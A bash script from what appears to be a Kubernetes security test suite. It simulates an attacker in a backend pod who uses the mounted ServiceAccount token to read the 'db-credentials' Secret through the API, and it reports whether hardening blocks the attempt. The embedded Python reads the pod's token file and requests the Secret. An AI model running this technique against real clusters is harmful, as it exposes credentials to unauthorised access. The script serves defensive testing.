#!/usr/bin/env bash
# Attack 01: from inside a pod, use its ServiceAccount token to read a Secret through the API.
# Simulates an attacker who already has code execution in the backend pod (T1552.007).
# The exec below stands in for that foothold; everything the snippet does uses only what the pod holds.
# Baseline: the token is mounted and shop-admin is cluster-admin, so the Secret is returned.
# Hardened: no token is mounted, or the token's account has no permission on Secrets.
set -euo pipefail
# shellcheck source=lib.sh
source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"
attack_init 01 token-secret-read

# Setup, as admin. If this fails the script stops and the result is ERROR, not BLOCKED.
# live_pod skips a pod still Terminating after a rollout (it would carry the previous state's token).
POD="$(live_pod "${NAMESPACE}" app=backend)"
[[ -n "${POD}" ]]

# The snippet runs in the pod. python is already in the backend image, so nothing is installed.
# It prints one marker line:
#   HTTP_200 ...    the API returned the Secret                     (goal reached)
#   DENIED ...      no token mounted, or the API answered 403       (a control refused)
#   ERR ...         anything else (network, DNS, timeout, 401, ...) (never counted as a block)
rc=0
out="$(kubectl -n "${NAMESPACE}" exec -i "${POD}" -- python - 2>&1 <<'PY'
import json, ssl, sys, urllib.error, urllib.request

SA = "/var/run/secrets/kubernetes.io/serviceaccount"
try:
    token = open(SA + "/token").read().strip()
except FileNotFoundError:
    print("DENIED NO_TOKEN no ServiceAccount token is mounted in this pod")
    sys.exit(3)

ctx = ssl.create_default_context(cafile=SA + "/ca.crt")
req = urllib.request.Request(
    "https://kubernetes.default.svc/api/v1/namespaces/shop/secrets/db-credentials",
    headers={"Authorization": "Bearer " + token},
)
try:
    with urllib.request.urlopen(req, context=ctx, timeout=10) as r:
        body = json.load(r)
    print("HTTP_200 secret=%s keys=%d" % (body["metadata"]["name"], len(body.get("data", {}))))
except urllib.error.HTTPError as e:
    message = json.loads(e.read()).get("message", "")
    if e.code == 403:
        print("DENIED HTTP_403 " + message)
        sys.exit(3)
    print("ERR HTTP_%d %s" % (e.code, message))
    sys.exit(1)
except Exception as e:
    print("ERR %s: %s" % (type(e).__name__, e))
    sys.exit(1)
PY
)" || rc=$?

# ^ anchors the patterns to the marker line, so the word DENIED inside an error message cannot match.
classify "${rc}" "${out}" '^HTTP_200 secret=db-credentials keys=[1-9]' '^DENIED (NO_TOKEN|HTTP_403)'
finish
